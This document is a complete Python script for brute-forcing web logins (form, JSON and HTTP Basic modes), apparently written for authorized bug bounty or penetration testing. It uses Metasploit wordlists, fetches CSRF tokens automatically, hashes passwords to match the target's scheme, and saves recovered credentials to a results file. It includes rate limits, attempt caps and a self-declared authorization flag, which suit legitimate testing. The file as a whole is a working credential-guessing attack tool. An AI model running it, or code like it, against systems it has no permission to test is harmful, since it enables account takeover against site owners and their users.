#!/usr/bin/env python3
"""Bounded login brute-force for authorized bug bounty / pentest targets.

Use only when the program policy explicitly permits automated authentication
attempts. Modes:
  form   POST urlencoded (default)
  json   POST application/json
  basic  HTTP Basic Authorization header

Dictionaries are read from existing Kali wordlists. This script never creates a
wordlist and never prints recovered passwords: the plaintext goes to the results
file at mode 0600, stdout only carries counts.

    python3 brute_login.py --url http://target/login --user admin \
      --failure "Invalid credentials" --rate 5 --threads 5 \
      --confirm-authorized \
      --results workspace/target/analyzed/auth-bypass/brute/found.tsv
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import os
import re
import sys
import threading
import time
from collections import Counter
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass
from html.parser import HTMLParser
from pathlib import Path

try:
    import requests
except ImportError:  # pragma: no cover
    sys.exit("ERROR: python3-requests is required")

SKILL = "auth-bypass"
WORDLIST_DIR = Path("/usr/share/wordlists/metasploit")
DEFAULT_PASS_FILE = WORDLIST_DIR / "burnett_top_1024.txt"
DEFAULT_COMBO_FILE = WORDLIST_DIR / "http_default_userpass.txt"
HARD_MAX_ATTEMPTS = 10_000
MAX_RATE = 50
CSRF_NAMES = {
    "csrf_token",
    "_csrf",
    "csrfmiddlewaretoken",
    "authenticity_token",
    "__requestverificationtoken",
    "_token",
}
FAIL_WORDS = (
    "invalid",
    "incorrect",
    "failed",
    "denied",
    "unauthorized",
    "wrong password",
    "user not found",
    "bad credentials",
)


@dataclass(frozen=True)
class Hit:
    user: str
    password: str
    status: int


class RateLimiter:
    def __init__(self, rate: float) -> None:
        self.interval = 1.0 / rate if rate > 0 else 0.0
        self._lock = threading.Lock()
        self._next = 0.0

    def wait(self) -> None:
        if self.interval <= 0:
            return
        with self._lock:
            now = time.monotonic()
            if self._next < now:
                self._next = now
            delay = self._next - now
            self._next += self.interval
        if delay > 0:
            time.sleep(delay)


class CSRFExtractor(HTMLParser):
    def __init__(self, wanted: str) -> None:
        super().__init__()
        self.wanted = wanted.lower()
        self.token: str | None = None

    def handle_starttag(self, tag: str, attrs) -> None:
        if tag != "input" or self.token is not None:
            return
        a = {k.lower(): (v or "") for k, v in attrs}
        if a.get("name", "").lower() == self.wanted:
            self.token = a.get("value")


def transform_password(password: str, algo: str, salt: str) -> str:
    raw = password.encode()
    if algo == "none":
        return password
    if algo == "base64":
        return base64.b64encode(raw).decode()
    if algo == "hex":
        return raw.hex()
    if algo == "sha256-salt":
        return hashlib.sha256(raw + salt.encode()).hexdigest()
    if algo == "salt-sha256":
        return hashlib.sha256(salt.encode() + raw).hexdigest()
    if algo in ("md5", "sha1", "sha256", "sha512"):
        return hashlib.new(algo, raw).hexdigest()
    raise ValueError(f"unsupported --hash value: {algo}")


def read_lines(path: Path, limit: int) -> list[str]:
    if not path.is_file():
        sys.exit(f"ERROR: dictionary not found: {path}")
    lines: list[str] = []
    with path.open("r", encoding="utf-8", errors="ignore") as handle:
        for line in handle:
            item = line.strip()
            if item and not item.startswith("#"):
                lines.append(item)
            if len(lines) >= limit:
                break
    return lines


def is_login_location(location: str) -> bool:
    low = (location or "").lower()
    return any(token in low for token in ("login", "signin", "sign-in", "auth", "error"))


def fetch_csrf(
    session: requests.Session,
    url: str,
    field: str,
    headers: dict[str, str],
    timeout: float,
    verify: bool,
    limiter: RateLimiter,
) -> str | None:
    limiter.wait()
    try:
        page = session.get(url, headers=headers, timeout=timeout, verify=verify)
    except requests.RequestException:
        return None
    parser = CSRFExtractor(field)
    parser.feed(page.text or "")
    return parser.token


def classify(response: requests.Response, args: argparse.Namespace) -> str:
    text = response.text or ""
    status = response.status_code
    if args.mode == "basic":
        return "fail" if status == 401 else "success"
    if status in args.success_status:
        return "success"
    if args.success and args.success in text:
        return "success"
    if args.failure:
        if args.failure in text:
            return "fail"
        if status in (301, 302, 303, 307, 308):
            location = response.headers.get("Location", "")
            return "fail" if is_login_location(location) else "success"
        return "success" if text else "candidate"
    if status == 401:
        return "fail"
    if status in (301, 302, 303, 307, 308):
        location = response.headers.get("Location", "")
        return "candidate" if is_login_location(location) else "success"
    if status == 200:
        low = text.lower()
        return "fail" if any(word in low for word in FAIL_WORDS) else "candidate"
    if 400 <= status < 500:
        return "fail"
    return "candidate"


def attempt(
    user: str,
    password: str,
    args: argparse.Namespace,
    limiter: RateLimiter,
) -> tuple[str, str, str, int]:
    headers = {
        "User-Agent": args.user_agent,
        "Accept": "text/html,application/json;q=0.9,*/*;q=0.8",
    }
    session = requests.Session()
    verify = not args.insecure
    try:
        if args.mode == "basic":
            token = base64.b64encode(f"{user}:{password}".encode()).decode()
            headers["Authorization"] = f"Basic {token}"
            limiter.wait()
            response = session.get(
                args.url, headers=headers, timeout=args.timeout,
                verify=verify, allow_redirects=False,
            )
        elif args.mode == "json":
            payload = dict(args.extra_pairs)
            payload[args.user_field] = user
            payload[args.pass_field] = transform_password(password, args.hash, args.salt)
            limiter.wait()
            response = session.post(
                args.url, json=payload, headers=headers, timeout=args.timeout,
                verify=verify, allow_redirects=False,
            )
        else:
            payload = dict(args.extra_pairs)
            if args.csrf_field:
                url = args.csrf_url or args.url
                token = fetch_csrf(
                    session, url, args.csrf_field, headers, args.timeout, verify, limiter
                )
                if token is None:
                    return (user, password, "error", 0)
                payload[args.csrf_field] = token
            payload[args.user_field] = user
            payload[args.pass_field] = transform_password(password, args.hash, args.salt)
            limiter.wait()
            response = session.post(
                args.url, data=payload, headers=headers, timeout=args.timeout,
                verify=verify, allow_redirects=False,
            )
    except requests.RequestException:
        return (user, password, "error", 0)
    return (user, password, classify(response, args), response.status_code)


def write_results(path: Path, hit: Hit | None) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    stamp = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    flags = os.O_WRONLY | os.O_CREAT | os.O_TRUNC
    fd = os.open(path, flags, 0o600)
    with os.fdopen(fd, "w", encoding="utf-8") as handle:
        handle.write("# auth-bypass result - sensitive, do not commit\n")
        if hit:
            handle.write(f"found\t{stamp}\t{hit.status}\t{hit.user}\t{hit.password}\n")
        else:
            handle.write(f"# None found - {stamp}\n")
    os.chmod(path, 0o600)


def parse_combo(line: str) -> tuple[str, str] | None:
    """Accept `user:pass` or whitespace-separated Kali combo rows."""
    if ":" in line:
        user, _, password = line.partition(":")
    else:
        parts = line.split(None, 1)
        if len(parts) != 2:
            return None
        user, password = parts
    user, password = user.strip(), password.strip()
    return (user, password) if user and password else None


def build_wordlists(args: argparse.Namespace) -> tuple[list[str], list[str]]:
    users: list[str] = []
    if args.combo_file:
        combos = []
        for line in read_lines(Path(args.combo_file), HARD_MAX_ATTEMPTS + 1):
            parsed = parse_combo(line)
            if parsed:
                combos.append(parsed)
        users = [u for u, _ in combos]
        passwords = [p for _, p in combos]
        return users, passwords

    if args.user_file:
        if not args.allow_user_list:
            sys.exit(
                "ERROR: --user-file implies username enumeration; pass --allow-user-list "
                "only when the program policy and scope explicitly provide the usernames"
            )
        users = read_lines(Path(args.user_file), HARD_MAX_ATTEMPTS + 1)
    else:
        users = [args.user]

    pass_path = Path(args.pass_file) if args.pass_file else DEFAULT_PASS_FILE
    passwords = read_lines(pass_path, HARD_MAX_ATTEMPTS + 1)
    return users, passwords


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--url", required=True)
    parser.add_argument("--mode", choices=("form", "json", "basic"), default="form")
    parser.add_argument("--user", default="admin",
                        help="single account identifier (default: admin for a one-off default check)")
    parser.add_argument("--user-file", default="")
    parser.add_argument("--allow-user-list", action="store_true")
    parser.add_argument("--confirm-authorized", action="store_true",
                        help="confirm the program policy permits automated authentication attempts")
    parser.add_argument("--pass-file", default="")
    parser.add_argument("--combo-file", default="")
    parser.add_argument("--user-field", default="username")
    parser.add_argument("--pass-field", default="password")
    parser.add_argument("--extra", action="append", default=[], metavar="KEY=VALUE")
    parser.add_argument("--csrf-url", default="")
    parser.add_argument("--csrf-field", default="")
    parser.add_argument("--hash", default="none",
                        choices=("none", "md5", "sha1", "sha256", "sha512",
                                 "sha256-salt", "salt-sha256", "base64", "hex"))
    parser.add_argument("--salt", default="")
    parser.add_argument("--success", default="")
    parser.add_argument("--failure", default="")
    parser.add_argument("--success-status", type=int, action="append", default=[])
    parser.add_argument("--threads", type=int, default=5)
    parser.add_argument("--rate", type=float, default=5.0, help="requests per second, max 50")
    parser.add_argument("--timeout", type=float, default=10.0)
    parser.add_argument("--user-agent", default="Mozilla/5.0 (X11; Linux x86_64) Authorized-Auth-Test")
    parser.add_argument("--results", required=True)
    parser.add_argument("--max-attempts", type=int, default=HARD_MAX_ATTEMPTS)
    parser.add_argument("--allow-outside-workspace", action="store_true")
    parser.add_argument("--insecure", action="store_true")
    parser.add_argument("--dry-run", action="store_true")
    args = parser.parse_args()

    if not re.match(r"^https?://", args.url):
        sys.exit("ERROR: --url must be http(s)")
    if not 1 <= args.threads <= 32:
        sys.exit("ERROR: --threads must be 1..32")
    if not 0 < args.rate <= MAX_RATE:
        sys.exit(f"ERROR: --rate must be >0 and <= {MAX_RATE}")
    if args.max_attempts > HARD_MAX_ATTEMPTS:
        sys.exit(f"ERROR: --max-attempts is capped at {HARD_MAX_ATTEMPTS}")
    if args.mode == "basic" and args.hash != "none":
        sys.exit("ERROR: --hash is not used with --mode basic")
    if args.mode == "basic" and (args.success or args.failure):
        print(f"[{SKILL}] note: basic mode ignores --success/--failure", file=sys.stderr)
    if args.combo_file and (args.pass_file or args.user_file):
        sys.exit("ERROR: --combo-file cannot be combined with --pass-file/--user-file")
    if not args.confirm_authorized:
        sys.exit(
            "ERROR: automated credential attempts require --confirm-authorized. "
            "Pass it only when the program policy explicitly permits them."
        )

    args.extra_pairs = {}
    for pair in args.extra:
        if "=" not in pair:
            sys.exit("ERROR: --extra expects KEY=VALUE")
        key, value = pair.split("=", 1)
        args.extra_pairs[key] = value

    results_path = Path(args.results)
    workspace = (Path.cwd() / "workspace").resolve()
    resolved = results_path.resolve()
    if not args.allow_outside_workspace and workspace not in resolved.parents:
        sys.exit(f"ERROR: --results must live under {workspace} "
                 "(pass --allow-outside-workspace for a lab)")

    users, passwords = build_wordlists(args)
    if args.combo_file:
        combos = list(zip(users, passwords))
        total = len(combos)
        work = combos[: min(total, args.max_attempts)]
    else:
        total = len(users) * len(passwords)
        work = [(u, p) for u in users for p in passwords][: min(total, args.max_attempts)]

    print(f"[{SKILL}] mode={args.mode} target={args.url} candidates={len(work)} "
          f"of={total} threads={args.threads} rate={args.rate}")
    if args.dry_run:
        print(f"[{SKILL}] dry-run: nothing sent")
        return 0
    if not work:
        write_results(results_path, None)
        print(f"[{SKILL}] result=none reason=empty-wordlist results={results_path}")
        return 1

    limiter = RateLimiter(args.rate)
    stop = threading.Event()
    counts: Counter[str] = Counter()
    statuses: Counter[int] = Counter()
    hit: Hit | None = None
    lock = threading.Lock()

    def job(user: str, password: str):
        if stop.is_set():
            return (user, password, "skipped", 0)
        return attempt(user, password, args, limiter)

    executor = ThreadPoolExecutor(max_workers=args.threads)
    try:
        futures = [executor.submit(job, user, password) for user, password in work]
        for future in as_completed(futures):
            user, password, verdict, status = future.result()
            with lock:
                counts[verdict] += 1
                statuses[status] += 1
            if verdict == "success":
                hit = Hit(user=user, password=password, status=status)
                stop.set()
                break
            if verdict == "candidate":
                print(f"[{SKILL}] candidate user={user} status={status} len={len(password)}")
    except KeyboardInterrupt:
        stop.set()
        executor.shutdown(wait=False, cancel_futures=True)
        write_results(results_path, hit)
        print(f"[{SKILL}] interrupted attempts={sum(counts.values())}")
        return 130
    finally:
        stop.set()
        executor.shutdown(wait=False, cancel_futures=True)

    write_results(results_path, hit)
    attempts_log = results_path.parent / "attempts.log"
    attempts_log.parent.mkdir(parents=True, exist_ok=True)
    stamp = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    with attempts_log.open("a", encoding="utf-8") as handle:
        handle.write(f"{stamp} target={args.url} mode={args.mode} attempts={sum(counts.values())} "
                     f"verdicts={dict(counts)} statuses={dict(statuses)} "
                     f"found={bool(hit)}\n")

    if hit:
        print(f"[{SKILL}] result=found user={hit.user} password_len={len(hit.password)} "
              f"status={hit.status} results={results_path}")
        return 0
    print(f"[{SKILL}] result=none attempts={sum(counts.values())} "
          f"verdicts={dict(counts)} results={results_path}")
    if set(counts) <= {"error", "skipped"}:
        return 3
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
